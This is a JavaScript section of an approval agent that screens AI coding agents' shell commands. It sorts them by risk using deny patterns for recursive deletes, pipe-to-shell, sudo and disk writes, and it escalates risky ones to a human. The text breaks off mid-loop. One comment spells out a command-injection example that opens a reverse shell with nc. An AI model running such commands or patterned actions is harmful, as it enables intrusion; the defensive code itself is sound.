// @a4-section server/approval-agent/part-02 -- moved verbatim from ../../approval-agent.js (V lines 1081-2076) by tools/split-section.js. Edit the body
// normally; after any edit run `node tools/split-section.js rebuild <entry>` (see docs/contributing/split-files.md).
module.exports = function a4Section(srv) { // @a4-prelude-begin
let IN_SCOPE_WRITE_HEADS, SCOPE_RANK, USER_BACKOFF_MS, _buildSessionContext, _isControlFlowClause,
  _isNoopBuiltinClause, _lifecyclePtyWriter, _settingBoolean, _stripLeadingControlKeyword, _userIsDriving,
  approvalNow, callBackgroundLlm, classifyDevSafeClause, classifyFindExecPolicy, classifyTrustedNetworkHost,
  commandHead, createClauseScopeWalker, createLauncherHeadNormalizer, crypto, dbModule, decidePause,
  describeProtectedWrite, escalationCommandParts, executeApprovalWrite, extractNetworkHost, getProvider,
  isReadOnlyHead, isSystemScopeClause, mcpAnnotations, mcpRisk, normalizeCommandSignature, splitClauses,
  verifyIfEnabled;
srv.$mirrors({
  IN_SCOPE_WRITE_HEADS: (v) => { IN_SCOPE_WRITE_HEADS = v; }, SCOPE_RANK: (v) => { SCOPE_RANK = v; },
  USER_BACKOFF_MS: (v) => { USER_BACKOFF_MS = v; }, _buildSessionContext: (v) => { _buildSessionContext = v; },
  _isControlFlowClause: (v) => { _isControlFlowClause = v; },
  _isNoopBuiltinClause: (v) => { _isNoopBuiltinClause = v; },
  _lifecyclePtyWriter: (v) => { _lifecyclePtyWriter = v; }, _settingBoolean: (v) => { _settingBoolean = v; },
  _stripLeadingControlKeyword: (v) => { _stripLeadingControlKeyword = v; },
  _userIsDriving: (v) => { _userIsDriving = v; }, approvalNow: (v) => { approvalNow = v; },
  callBackgroundLlm: (v) => { callBackgroundLlm = v; },
  classifyDevSafeClause: (v) => { classifyDevSafeClause = v; },
  classifyFindExecPolicy: (v) => { classifyFindExecPolicy = v; },
  classifyTrustedNetworkHost: (v) => { classifyTrustedNetworkHost = v; },
  commandHead: (v) => { commandHead = v; }, createClauseScopeWalker: (v) => { createClauseScopeWalker = v; },
  createLauncherHeadNormalizer: (v) => { createLauncherHeadNormalizer = v; }, crypto: (v) => { crypto = v; },
  dbModule: (v) => { dbModule = v; }, decidePause: (v) => { decidePause = v; },
  describeProtectedWrite: (v) => { describeProtectedWrite = v; },
  escalationCommandParts: (v) => { escalationCommandParts = v; },
  executeApprovalWrite: (v) => { executeApprovalWrite = v; },
  extractNetworkHost: (v) => { extractNetworkHost = v; }, getProvider: (v) => { getProvider = v; },
  isReadOnlyHead: (v) => { isReadOnlyHead = v; }, isSystemScopeClause: (v) => { isSystemScopeClause = v; },
  mcpAnnotations: (v) => { mcpAnnotations = v; }, mcpRisk: (v) => { mcpRisk = v; },
  normalizeCommandSignature: (v) => { normalizeCommandSignature = v; },
  splitClauses: (v) => { splitClauses = v; }, verifyIfEnabled: (v) => { verifyIfEnabled = v; },
});
// @a4-prelude-end

// The crisp, OBJECTIVE reason a command was sent to review instead of auto-approved
// — a category + sentence, NOT the AI verifier's vague free-text. First match wins
// (priority order). Shown in the session banner and the Pending group's "Why
// escalated" so the user can tell at a glance WHY (e.g. "Runs arbitrary code
// (node -e)") rather than reading a misleading `cd …` label.
function classifyBlockReason(context) {
  const cmd = String((context && context.command) || '').trim();
  const lc = cmd.toLowerCase();
  if (!cmd) return { category: 'unrecognized', reason: 'Could not parse the command — review before allowing.' };

  // 1) High-risk shell patterns (mirrors reviewWithHeuristics' highRisk list).
  const highRisk = [
    [/rm\s+-rf?\s+(?!\/(?:private\/)?tmp\/)[\/~]/, 'recursive delete outside /tmp (rm -rf)'],
    [/--force\b|force.?push/, 'a force operation (--force / force-push)'],
    [/\bsudo\s/, 'running as root (sudo)'],
    [/\bchmod\s+777\b/, 'world-writable permissions (chmod 777)'],
    [/(?:curl|wget)[\s\S]*\|\s*sh\b/, 'pipe-to-shell (curl … | sh)'],
    [/\bdrop\s+table\b/, 'dropping a database table'],
    [/>\s*\/(?:etc|usr)\/|>\s*\/var\/(?!folders\/)/, 'writing to a system directory'],
    [/\bmkfs\b|\bdd\s+if=/, 'a low-level disk write (dd / mkfs)'],
  ];
  for (const [re, why] of highRisk) {
    if (re.test(lc)) return { category: 'high-risk-pattern', reason: `Matches a high-risk pattern: ${why}.` };
  }

  // 2) Arbitrary code execution — can't be statically certified safe.
  const arbitrary = [
    [/\bnode\s+-e\b/, 'node -e'], [/\bnode\s+--eval\b/, 'node --eval'],
    [/\bpython3?\s+-c\b/, 'python -c'], [/\b(?:ba)?sh\s+-c\b/, 'sh -c'],
    [/\bperl\s+-e\b/, 'perl -e'], [/\bruby\s+-e\b/, 'ruby -e'], [/\beval\s/, 'eval'],
  ];
  for (const [re, name] of arbitrary) {
    if (re.test(lc)) return { category: 'arbitrary-code', reason: `Runs arbitrary code (\`${name}\`) — can't be statically certified safe; review to allow.` };
  }

  // 3) find -exec runs an arbitrary command per match.
  if (/\bfind\b[\s\S]*-exec\b/.test(lc)) {
    return { category: 'find-exec', reason: 'Uses `find -exec`, which runs an arbitrary command for each match.' };
  }

  // 4) Nothing matched a known-safe allowlist entry.
  return { category: 'unrecognized', reason: 'Not on the safe-command allowlist — needs review.' };
}

// Hard ceiling on the auto-approval verifier's LLM round-trip. The inner builtin
// verifier already has its own ~20s budget (lib/auto-approval-verifier BUILTIN_TIMEOUT_MS)
// and the Memda status fetch a 2.5s AbortSignal — but the await at the call sites had no
// overall guard, so a provider that ignores its abort signal could strand a live approval
// prompt indefinitely. This sits
// just above the inner budget: it normally never fires (the inner timeout wins, preserving
// the verifier verdict) and only trips on a true hang.
const VERIFIER_OVERALL_TIMEOUT_MS = 25_000;

// Resolve `promise`, but never settle later than `ms`. On timeout OR rejection, resolve to
// `fallback`. The verifier is fail-OPEN (a disabled/unknown verdict → approve), so the safe
// fallback for a wedged verifier is the same "no block" sentinel — a stuck banner is worse
// than approving a medium-risk op the blocklist already cleared.
function _withTimeout(promise, ms, fallback) {
  let timer;
  const guard = new Promise((resolve) => { timer = setTimeout(() => resolve(fallback), ms); });
  return Promise.race([
    Promise.resolve(promise).then(
      (v) => { clearTimeout(timer); return v; },
      () => { clearTimeout(timer); return fallback; },
    ),
    guard,
  ]);
}

// Verifier posture (proposal). The LLM verifier is fail-OPEN — when
// it can't produce a confident "unsafe" verdict (disabled, timeout, errored,
// 'unknown') the approval proceeds. That is correct for the bounded-blast-radius
// MEDIUM tier, but for HIGH-risk commands it means "approved blind" whenever the
// verifier can't vouch — which is exactly what happens when the background verifier
// times out. So HIGH risk fails CLOSED: unless the
// verifier POSITIVELY cleared it (enabled + verdict==='safe'), escalate to the
// human instead of auto-approving. The dangerous-command blocklist remains the
// deterministic hard gate above all of this; this is the second net for the
// high-risk heuristic patterns (rm -rf /, --force, drop table, sudo, dd, …).
function _highRiskNeedsHumanWhenUnverified(riskLevel, verifier) {
  if (riskLevel !== 'high') return false;
  const positivelyCleared = !!(verifier && verifier.enabled && verifier.verdict === 'safe');
  return !positivelyCleared;
}

// Approval posture (proposal) — one global knob over the UNCERTAIN MEDIUM tier
// only. It NEVER weakens the hard floors: the dangerous-command blocklist, deny
// rules, the HIGH-risk fail-closed gate (_highRiskNeedsHumanWhenUnverified), and
// forced egress escalation all run regardless of posture. User-allowed commands and
// learned-rule matches are explicit trust and are never held. Low risk always
// auto-approves. So posture moves exactly one boundary: what to do with a
// pure-heuristic ('auto') MEDIUM-risk action.
//   - cautious   → hold it for the human (escalate) instead of fail-open approving
//   - balanced   → today's behavior (verifier second-opinion, then approve)
//   - autonomous → trust the heuristic and skip the LLM verifier round-trip for medium
const APPROVAL_POSTURES = new Set(['cautious', 'balanced', 'autonomous']);
function _approvalPosture() {
  try {
    if (!dbModule || typeof dbModule.getSetting !== 'function') return 'balanced';
    const v = String(dbModule.getSetting('approval_posture', 'balanced') || 'balanced').toLowerCase();
    return APPROVAL_POSTURES.has(v) ? v : 'balanced';
  } catch { return 'balanced'; }
}
// Autonomous trusts the heuristic for MEDIUM and skips the (slower, sometimes
// timing-out) LLM verifier. HIGH still runs it. decidedBy guards keep this to the
// pure-heuristic tier.
function _postureSkipsMediumVerifier(posture, riskLevel) {
  return posture === 'autonomous' && riskLevel === 'medium';
}
// Cautious holds an uncertain MEDIUM for the human. Only the 'auto' (pure-heuristic)
// tier — never a user-allow, a learned rule, low, or high.
function _postureHoldsMedium(posture, riskLevel, decidedBy) {
  return posture === 'cautious' && riskLevel === 'medium' && decidedBy === 'auto';
}

async function _verifyAutoApprovalOrBlock(sessionId, session, context, broadcastFn, label, source, riskLevel, callModel) {
  // Verifier scope: medium+ risk only. Clearly low-risk/read-only approvals skip
  // the LLM second opinion — keeps the fast path fast and usable offline.
  if (riskLevel && riskLevel !== 'medium' && riskLevel !== 'high') return null;
  // Posture: autonomous trusts the heuristic for the medium tier and skips
  // the verifier entirely (HIGH still runs it below). Cautious is handled after the
  // verdict so it can hold an otherwise-approved medium.
  const posture = _approvalPosture();
  if (_postureSkipsMediumVerifier(posture, riskLevel) && source === 'auto') return null;
  // Attach the warm session-context packet (goal + cwd) so the built-in verifier
  // can judge GOAL-ALIGNMENT, not just the command in isolation. Single point —
  // covers both call sites (allow-by-default + approval-rescue). Never overwrite a
  // packet the caller already supplied.
  if (context && !context.sessionContext) context.sessionContext = await _buildSessionContext(session); if (context && !context.sessionId) context.sessionId = sessionId;
  // approval-rescue has no heuristic scope computed at this call site.
  const heuristicScope = context.heuristicScope || 'none';
  // Fail-open if the verifier wedges: a disabled-shaped verdict ⇒ the guard below
  // returns null ⇒ the approval proceeds, same as an 'unknown'/timeout verdict.
  const verifier = await _withTimeout(
    verifyIfEnabled({ context, dbModule, callModel }),
    VERIFIER_OVERALL_TIMEOUT_MS,
    { enabled: false },
  );
  // Escalate when EITHER (a) CODE's decidePause says the verifier's structured
  // verdict pauses, OR (b) the command is HIGH risk and the verifier could
  // not positively clear it (posture — see _highRiskNeedsHumanWhenUnverified).
  // MEDIUM risk stays fail-open: a disabled verifier or an 'unknown'/timeout
  // verdict falls through to APPROVE, so the fast path stays fast and usable
  // offline. The dangerous-command blocklist remains the deterministic hard
  // gate above this.
  const pauseDecision = decidePause(verifier, heuristicScope);
  const isUnsafe = pauseDecision.pause;
  const highRiskUnverified = !isUnsafe && _highRiskNeedsHumanWhenUnverified(riskLevel, verifier);
  // Cautious posture: hold an otherwise-approved pure-heuristic MEDIUM for the human.
  const cautiousHold = !isUnsafe && !highRiskUnverified && _postureHoldsMedium(posture, riskLevel, source);
  if (!isUnsafe && !highRiskUnverified && !cautiousHold) return null;

  // Prefer the OBJECTIVE block reason (the category — e.g. "Runs arbitrary code
  // (node -e)") over the verifier's vague free-text, so the banner + Pending group
  // tell the user WHY it was held. Fall back to the verifier's reason (unsafe case),
  // a cautious-posture message, or the high-risk-unverified message, then a default.
  const blocked = classifyBlockReason(context);
  const reason = blocked.reason
    || (isUnsafe
      ? (verifier.reason || 'Auto-approval verifier flagged this command as high risk.')
      : cautiousHold
        ? 'Cautious posture — holding this medium-risk action for your approval.'
        : 'High-risk command could not be automatically verified — approve once to allow it.');
  const parts = escalationCommandParts(context);
  // The group key the Permission "Pending" tab will bucket this under — same fn the
  // endpoint uses (lib/escalation-review.commandHead over the signature), so the
  // banner's Review → can deep-link to the exact card.
  const groupKey = (() => { try { return commandHead(parts.signature) || ''; } catch { return ''; } })();
  const decision = {
    sessionId,
    toolName: context.toolName,
    // Record the ACTUAL command (not "Bash command") + a stable grouping signature
    // so the Permission "Needs Review" surface can group escalations by type.
    commandSummary: parts.title || label || context.toolName,
    commandSignature: parts.signature || '',
    fullContext: String(context.fullContext || '').slice(0, 2000),
    warning: context.warning || '',
    decision: 'escalated',
    reasoning: reason,
    decidedBy: cautiousHold ? 'posture' : 'verifier',
    riskLevel: cautiousHold ? 'medium' : 'high',
    ...(isUnsafe ? { reasonCode: pauseDecision.reasonCode } : {}),
  };
  let decisionId;
  try { decisionId = await dbModule.addApprovalDecision?.(decision); } catch (e) { console.error('[approval-agent] verifier DB error:', e.message); }
  try {
    broadcastFn(sessionId, session, {
      type: 'approval-decision',
      sessionId,
      decision: 'escalated',
      decidedBy: cautiousHold ? 'posture' : 'verifier',
      decisionId,
      // Banner shows the actual command (matches the recorded commandSummary),
      // not the heuristic rule label.
      label: parts.title || label || context.toolName || 'Approval needs review',
      reasoning: reason,
      // The objective category + the Pending group key, so the client can show the
      // right reason and the Review → button can deep-link to the matching group.
      blockCategory: blocked.category || '',
      groupKey,
      riskLevel: decision.riskLevel,
      verifierSource: source || '',
      verifierVerdict: verifier.verdict || (highRiskUnverified ? 'unverified' : ''),
      ...(isUnsafe ? { reasonCode: pauseDecision.reasonCode } : {}),
      command: String(context.command || '').slice(0, 500),
      warning: context.warning || '',
    });
  } catch {}
  return { blocked: true, verifier, reason };
}

// Split a shell command into its top-level clauses on the same separators Claude
// Code's own permission model recognizes (&& || ; | |& & and newlines), while
// respecting single/double quotes, backtick and $( )/$(( )) substitution nesting so
// an operator INSIDE a quote or substitution does not split. A compound command is
// only as safe as its riskiest clause, so risk is evaluated per-clause and MAX'd —
// otherwise `cat x; kill -9 PID` inherits `cat`'s low risk (a real auto-approver
// hole, and the same class as Cursor's `&&`-allowlist-bypass CVE).
// the tokenizer now lives in lib/approval-clause-policy.js's
// `splitClauses` (which also owns the heredoc-opaque state); this stays a
// one-line delegate so every caller/test keeps receiving plain clause
// strings (heredoc body lines excluded — never a clause of their own).
function _splitShellClauses(cmd) {
  return splitClauses(cmd).clauses.filter((c) => c.kind !== 'heredoc_body').map((c) => c.text);
}

// #2: process-control clause — terminating processes (kill/pkill/killall, or a
// pipeline ending in `xargs kill`). Never blanket auto-approved as "low": it's a
// legitimate dev action (kill a dev server) but the user/AI must vouch for the
// target, so it routes to review (and, in the context-aware judge, goal-alignment).
function _isProcessControlClause(clause) {
  return /\b(?:kill|pkill|killall)\b/.test(clause) || /\bxargs\b[\s\S]*\bkill\b/.test(clause);
}

// --- Dev-instance cleanup family -------------------------------------------
// Stopping a local dev server and removing its /tmp scratch is a routine,
// repeated action (lsof -ti :PORT | xargs kill ; rm -rf /tmp/<scratch>). On its
// own each piece classifies 'medium' (kill = process control, rm = unrecognized)
// so it parks the agent every time. These three helpers recognize ONLY that
// narrow shape; anything broader (kill by name, kill -1, rm outside /tmp, a
// `..` escape) does NOT match and falls through to the normal medium/high path.

// Shell metacharacters that introduce EXECUTION or expansion: command/process
// substitution ($(…) / `…` / <(…)), brace/arith expansion, redirects, subshells.
// Any clause containing these is disqualified from the auto-approve allowlist —
// otherwise `rm -rf /tmp/x$(nc attacker 9 -e /bin/sh)` would pass the /tmp-shape
// check (the substitution is glued to a /tmp token with no whitespace) and the
// embedded command would run. Pipes/semicolons are NOT here: the splitter
// already breaks on them, so each clause is classified on its own. `*?[]` glob
// chars are allowed (rm of /tmp/memda-stream*.txt is a normal cleanup).
function _hasShellExecMetachars(s) {
  return /[`$()<>{}\\]/.test(String(s || ''));
}

// `rm [-flags] <targets>` where EVERY target is strictly under /tmp/ (at least
// one segment below /tmp, no bare /tmp, no `..` escape) and contains only safe
// path/glob characters. Recursive is fine here — the blast radius is confined to
// temp scratch. A substitution/expansion anywhere in the clause disqualifies it.
function _isTmpScopedRmClause(clause) {
  const c = String(clause || '').trim();
  if (!/^rm\b/.test(c)) return false;
  if (_hasShellExecMetachars(c)) return false;
  const targets = [];
  let flagsDone = false;
  for (const tok of c.split(/\s+/).slice(1)) {
    if (!flagsDone && tok === '--') { flagsDone = true; continue; }
    if (!flagsDone && /^-/.test(tok)) continue;
    targets.push(tok.replace(/^['"]|['"]$/g, ''));
  }
  if (!targets.length) return false;
  return targets.every((t) => !/\/\.\.?(\/|$)/.test(t) && /^\/tmp\/[\w.\-/*?[\]]+$/.test(t));
}

// Port-scoped process termination: `lsof -ti :PORT | xargs kill [-SIG]` (fed by
// the lsof producer in the same pipeline) or `kill [-SIG] <numeric pids>`. Never
// matches a kill of process group/all (`-1`) or kill-by-name (pkill/killall).
function _isPortScopedKillClause(clause) {
  const c = String(clause || '').trim();
  if (_hasShellExecMetachars(c)) return false;
  if (/\bpkill\b|\bkillall\b/.test(c)) return false;
  if (/\bkill\b[\s\S]*(?:^|\s)-1\b/.test(c)) return false; // kill … -1 (all/process-group)
  if (/^xargs\b[\s\S]*\bkill\b/.test(c)) return true;      // PIDs arrive via stdin from lsof
  const m = c.match(/^kill\b(.*)$/);
  if (!m) return false;
  const targets = m[1].trim().split(/\s+/).filter(Boolean).filter((a) => !a.startsWith('-'));
  return targets.length > 0 && targets.every((a) => /^\d+$/.test(a));
}

// `lsof -ti :PORT` style PID producer (terse + by-port). Read-only; only useful
// here as the safe left side of the port-kill pipeline.
function _isDevPortLsofClause(clause) {
  const c = String(clause || '').trim();
  if (_hasShellExecMetachars(c)) return false;
  return /^lsof\b/.test(c) && /-[a-z]*t/.test(c) && /:\d{2,5}\b/.test(c);
}

// True only when the WHOLE command is the dev-cleanup family: every clause is a
// port-scoped kill, a /tmp-scoped rm, the lsof PID producer, a sleep, or an
// inherently-harmless assignment/control-flow keyword. Deliberately NARROW so it
// does not punch through the per-clause-max process-control guardrail (the
// Cursor `&&`-allowlist-bypass CVE class): a kill clause only counts as cleanup
// when the command ALSO contains an `lsof :PORT` producer (i.e. killing whatever
// holds a local port) — a bare `kill -9 <pid>`, a kill mixed with any unrelated
// command, or a kill-by-name (pkill/killall) all stay 'medium' → verifier.
// Operates on the already-unwrapped, lowercased command.
function _isDevCleanupCommand(cmd) {
  const clauses = _splitShellClauses(cmd);
  if (!clauses.length) return false;
  let sawLsofPort = false, sawKill = false, sawTmpRm = false;
  for (const raw of clauses) {
    const c = _stripLeadingControlKeyword(raw).trim();
    if (!c) continue;
    // Any exec metacharacter ($()/`…`/<()/>()/{}/subshell/redirect) disqualifies
    // the whole command BEFORE the harmless-looking skips below — otherwise a
    // clause like `FOO=<(nc …)` (skipped as a bare assignment) or a redirect to
    // an arbitrary file would smuggle execution into an auto-approved teardown.
    if (_hasShellExecMetachars(c)) return false;
    if (_isControlFlowClause(c)) continue;
    if (/^\w+=/.test(c) && !/\$\((?!\()/.test(c) && !/`/.test(c)) continue; // bare assignment
    if (/^sleep\s+[\d.]+\s*$/.test(c)) continue;
    if (_isDevPortLsofClause(c)) { sawLsofPort = true; continue; }
    if (_isPortScopedKillClause(c)) { sawKill = true; continue; }
    if (_isTmpScopedRmClause(c)) { sawTmpRm = true; continue; }
    return false; // any other clause disqualifies the whole command
  }
  // A kill only qualifies as dev-cleanup when paired with an lsof port producer;
  // otherwise it stays medium (the process-control guardrail). A pure /tmp-scoped
  // rm needs no lsof — its blast radius is confined to scratch.
  if (sawKill && !sawLsofPort) return false;
  return sawKill || sawTmpRm;
}

// Refresh the shared MCP annotation registry (lib/mcp-risk) so authoritative
// read/write classifications override the verb heuristic. The registry is the
// curated authoritative seed (mcp-annotations.CURATED_ANNOTATIONS) as the BASE,
// with the persisted `mcp_tool_annotations` setting (live-harvested from servers'
// tools/list, or operator-set) layered ON TOP — so a server that declares its own
// hints wins over our guess. The seed loads even when the setting is absent or the
// db is unavailable, so read-only tools whose verb the heuristic doesn't recognize
// (an example code-search MCP's detect_changes / trace_path) never strand. TTL-cached and
// change-gated so the hot approval path doesn't re-read/re-parse every call; tolerant
// of bad JSON. Shared by every decision path (all funnel through reviewWithHeuristics).
const MCP_ANNO_TTL_MS = 5000;
let _mcpAnnoRaw;
let _mcpAnnoAt = 0;
let _mcpAnnoSeeded = false;
// Normalize a persisted value (a "server/tool"→hints map, or an array of
// {server, tool, ...hints}) into a plain "server/tool"→hints map for merging.
function _annoToMap(parsed) {
  if (Array.isArray(parsed)) {
    const m = {};
    for (const e of parsed) {
      if (e && typeof e === 'object' && e.server && e.tool) {
        const { server, tool, ...hints } = e;
        m[`${String(server).toLowerCase()}/${String(tool).toLowerCase()}`] = hints;
      }
    }
    return m;
  }
  return (parsed && typeof parsed === 'object') ? parsed : {};
}
function _refreshMcpAnnotations() {
  try {
    const now = Date.now();
    if (_mcpAnnoSeeded && now - _mcpAnnoAt < MCP_ANNO_TTL_MS) return;
    let raw = null;
    if (dbModule && typeof dbModule.getSetting === 'function') {
      raw = dbModule.getSetting('mcp_tool_annotations', null);
    }
    if (_mcpAnnoSeeded && raw === _mcpAnnoRaw) { srv.$set('_mcpAnnoAt', now); return; } // unchanged
    srv.$set('_mcpAnnoAt', now);
    srv.$set('_mcpAnnoRaw', raw);
    const parsed = raw == null ? {} : (typeof raw === 'string' ? JSON.parse(raw) : raw);
    mcpRisk.loadAnnotations({ ...mcpAnnotations.CURATED_ANNOTATIONS, ..._annoToMap(parsed) });
    srv.$set('_mcpAnnoSeeded', true);
  } catch { /* keep whatever is registered; never block a decision on this */ }
}

// Simple heuristic review when no API key is available
function reviewWithHeuristics(context) {
  const cmd = (context.command || '').toLowerCase();
  // Strip transparent command wrappers (time, env, nice, nohup) so the actual
  // command is matched against patterns. "time curl ..." should match curl rules.
  const cmdUnwrapped = cmd.replace(/^(#[^\n]*\n\s*)*/, '').replace(/^(time|env|nice|nohup|command)\s+/g, '');
  // Strip Unicode bullets/icons (⏺●) from tool name before matching
  const tool = (context.toolName || '').replace(/^[⏺●\s]+/, '').toLowerCase();
  const warning = (context.warning || '').toLowerCase();

  if (/^mcp\b/.test(tool)
      && /\bmemda\.memda_memory_status\b|\bmemda\b[\s\S]*\bmemda_memory_status\b/.test(cmd)) {
    return { decision: 'approve', reasoning: 'Read-only Memda memory status MCP call (heuristic)', riskLevel: 'low',
      ruleLabel: 'Memda memory status', rulePattern: 'memda.*memda_memory_status',
      ruleDescription: 'Read Memda MCP memory status' };
  }

  // MCP tool calls: auto-approve clearly READ-ONLY operations (navigate,
  // snapshot, read, list, query, etc.). Mutating MCP ops (click, type, fill,
  // run_code, evaluate, upload, write, delete, …) deliberately fall through to
  // the AI reviewer/verifier (medium). Matches both the cleaned tool name
  // (e.g. "plugin:playwright:playwright – navigate to a url") and the raw
  // "mcp__…" / "(mcp)" command text.
  const isMcp = /^(?:plugin:|mcp__|mcp\b)/i.test(tool) || /\(mcp\)/i.test(cmd);
  if (isMcp) {
    _refreshMcpAnnotations(); // pick up any persisted authoritative annotations
    // The whole MCP decision — first-party Memda annotation classification, then the
    // read-vs-medium verb heuristic — lives in lib/mcp-risk.reviewMcpCall (shared with
    // the MCP(...) permission-rule matcher so the two never drift). This branch was
    // moved there so `reviewWithHeuristics` stays within its frozen size budget.
    return mcpRisk.reviewMcpCall(context, { tool, cmd });
  }

  // Network-access approvals (Codex "Do you want to approve network access to <host>?").
  // Hosts in named, built-in service profiles auto-approve (low). Every other host force-escalates
  // to a granular, generalized Network(<host>) Pending rule — NOT to the LLM verifier,
  // which can't reason about egress and would let it through when uncertain/down. The
  // verifier is a fail-OPEN gate; egress must fail-CLOSED to the human.
  if (/^network\b/.test(tool) || context.networkHost) {
    const rawHost = String(
      context.networkHost || extractNetworkHost(context.command) || extractNetworkHost(context.warning),
    ).toLowerCase();
    const networkPolicy = classifyTrustedNetworkHost(rawHost);
    const host = networkPolicy.host || rawHost;
    if (networkPolicy.trusted) {
      return { decision: 'approve', reasoning: `Network access to trusted ${networkPolicy.profile} host ${host} (deterministic policy)`, riskLevel: 'low',
        policyProfile: networkPolicy.profile,
        ruleLabel: `Network access to ${host}`, rulePattern: `Network(${host})`,
        ruleDescription: `Auto-approve network access to ${host}` };
    }
    return { decision: 'escalate', forceEscalate: true, riskLevel: 'medium', grantTarget: host,
      reasoning: host
        ? `Network access to ${host} is not on the egress allowlist — approve once to allow it for the future.`
        : 'Network access requested — approve once to allow this host for the future.',
      ruleLabel: host ? `Network access to ${host}` : 'Network access',
      rulePattern: host ? `Network(${host})` : '',
      ruleDescription: host ? `Allow network access to ${host}` : 'Allow network access' };
  }

  // Artifact tool — publishes a local file to a claude.ai web page (network
  // egress of local content + a shareable page). Never blanket-approve: escalate
  // to a granular Artifact(<dir>) rule scoped to the EXACT project dir so the user
  // can allow-once-for-this-project (parity with Claude's own "don't ask again for
  // Artifact commands in <dir>"), while a publish from an unexpected project still
  // stops. Mirrors the Network(<host>) egress gate above: fail-CLOSED to the human,
  // NOT to the LLM verifier (which can't reason about egress), and EXACT (not a
  // `:*` prefix) so a sibling like `<dir>-x` — whose leading `-` is a prefix
  // word boundary — can't ride in on the rule. context.command is the project dir
  // (cwd); the actual file is in context.files, surfaced in the reason.
  if (tool === 'artifact') {
    const dir = String(context.command || '').trim();
    const file = (Array.isArray(context.files) && context.files[0]) || '';
    const scoped = /^\//.test(dir); // build a scoped rule only from an absolute dir
    const where = dir || 'this project';
    return {
      decision: 'escalate', forceEscalate: true, riskLevel: 'medium', grantTarget: scoped ? dir : '',
      reasoning: `Publishing ${file || 'a file'} to the web (claude.ai Artifact) — approve once to allow Artifact publishes from ${where}.`,
      ruleLabel: dir ? `Artifact publish from ${dir}` : 'Artifact publish',
      rulePattern: scoped ? `Artifact(${dir})` : '',
      ruleDescription: `Allow Artifact (publish-to-web) from ${where}`,
    };
  }

  // Low-risk tools — auto-approve immediately (before high-risk content check,
  // because Edit/Write diffs may contain code with "drop table" or "rm -rf" as
  // string literals — those are code content, not dangerous operations).
  const lowRisk = [
    /^(read|glob|grep|webfetch|web ?search|notebookedit)/, // Read-only tools (incl. Web Search — read-only, no side effects, same tier as WebFetch)
    /^(edit|write)\b/, // Edit/Write to project files — normal dev workflow
  ];
  for (const re of lowRisk) {
    if (re.test(tool)) {
      return { decision: 'approve', reasoning: 'Standard dev tool (heuristic)', riskLevel: 'low',
        ruleLabel: `${context.toolName} operations`, rulePattern: context.toolName.replace(/\s+/g, '\\\\s+'),
        ruleDescription: `Auto-approve ${context.toolName} operations` };
    }
  }

  const findExecPolicy = classifyFindExecPolicy(cmdUnwrapped || cmd);
  if (findExecPolicy) return findExecPolicy;

  // High-risk patterns — escalate. Checked against the WHOLE command (and the
  // provider warning) because a danger substring (rm -rf /, curl|sh) is dangerous
  // regardless of where clause boundaries fall.
  const highRisk = [
    /rm\s+-rf?\s+(?!\/(?:private\/)?tmp\/)[\/~]/, /force.?push/, /--force/, /drop\s+table/i,
    /delete.*production/i, /(?:sudo|doas|pkexec|run0)\s/, /chmod\s+777/, /curl.*\|\s*sh/,
    // /private-aware (macOS's real filesystem paths for /etc, /usr,
    // /var live under /private/ — /private/var/folders keeps the same
    // scratch exception as plain /var/folders).
    />\s*(?:\/private)?\/etc\//, />\s*(?:\/private)?\/usr\//, />\s*(?:\/private)?\/var\/(?!folders\/)/, /mkfs/,
    /dd\s+if=(?!\/dev\/(u?random|zero)\b.*>\s*\/tmp\/)/,
  ];
  for (const re of highRisk) {
    if (re.test(cmd) || re.test(warning)) {
      // `/sudo\s/` exits HERE, never via the clause loop — apply the system-scope floor too (escalation-only).
      return { decision: 'escalate', reasoning: 'High-risk operation detected (heuristic)', riskLevel: 'high', heuristicScope: isSystemScopeClause(cmdUnwrapped || cmd) ? 'out_of_scope' : undefined };
    }
  }

  // Dev-instance cleanup family (stop a local dev server + delete its /tmp
  // scratch). Recognized as a WHOLE-command shape so the port-scoped kill and
  // the /tmp-scoped rm — which each look 'medium' in isolation — don't park the
  // agent on every teardown. Runs AFTER the high-risk scan (so a non-/tmp rm or
  // sudo still wins) and the dangerous-command blocklist remains the hard floor.
  if (_isDevCleanupCommand(cmdUnwrapped || cmd)) {
    return { decision: 'approve', reasoning: 'Dev-instance cleanup — port-scoped kill + /tmp scratch removal (heuristic)', riskLevel: 'low',
      ruleLabel: 'Dev cleanup', rulePattern: '', ruleDescription: 'Stop a local dev server (lsof :PORT | xargs kill) and remove its /tmp scratch files' };
  }

  // Local dev operations that are safe to auto-approve — matched PER CLAUSE.
  // (line-budget headroom): the pattern table itself and
  // the sanitize-then-match-then-demote logic now live in
  // lib/approval-scope.js as `classifyDevSafeClause` (no line cap there).

  // Per-clause MAX-risk: the command auto-approves as low ONLY if EVERY clause is
  // a known-safe dev operation. Any clause that terminates processes (#2) or is
  // unrecognized makes the whole command 'medium' → AI reviewer/verifier (which,
  // with session context, can still auto-approve a goal-aligned action).
  const clauses = _splitShellClauses(cmdUnwrapped || cmd);
  // Original-case clauses, parallel to `clauses`, for rules flagged
  // caseSensitive (case is security-relevant for git's -C vs -c). Splitting is
  // case-independent, so indices line up 1:1.
  const cmdRawUnwrapped = String(context.command || '')
    .replace(/^(#[^\n]*\n\s*)*/, '')
    .replace(/^(time|env|nice|nohup|command)\s+/gi, '');
  const clausesRaw = _splitShellClauses(cmdRawUnwrapped);
  let firstSafe = null;
  let review = null;
  // Tracks that at least one clause was skipped as inherently harmless (a bare
  // assignment or pure control-flow keyword). Used so a command made ENTIRELY of
  // such clauses (e.g. `DEV_CTM_PORT=4856; DEV_MEMDA_PORT=4857`) classifies low
  // instead of falling through to the medium default — it executes nothing.
  let skippedSafe = false;
  let protectedWrite = false, protectedTranscript = false, worstScope = 'none', systemScope = false; // worst write scope, surfaced as `heuristicScope`; systemScope = floor
  let scopeTrusted = true; // false once any clause's head can write outside what the shell-level scan sees
  // (readability): split from one long statement; reuses
  // lib/approval-scope.js's own SCOPE_RANK rather than a second local copy.
  const scopeCtx = { // the walker below reads the command in this context's own dialect
    cwd: context.cwd || '',
    worktreeRoot: context.worktreeRoot || '',
    additionalDirectories: Array.isArray(context.additionalDirectories) ? context.additionalDirectories : [], dialect: context.dialect, platform: context.platform,
  };
  const scopeWalker = createClauseScopeWalker(scopeCtx);
  const launcherHeads = createLauncherHeadNormalizer(scopeCtx, context.projectRoot);
  for (let ci = 0; ci < clauses.length; ci += 1) {
    let clause = clauses[ci];
    let clauseRaw = clausesRaw[ci] != null ? clausesRaw[ci] : clause;
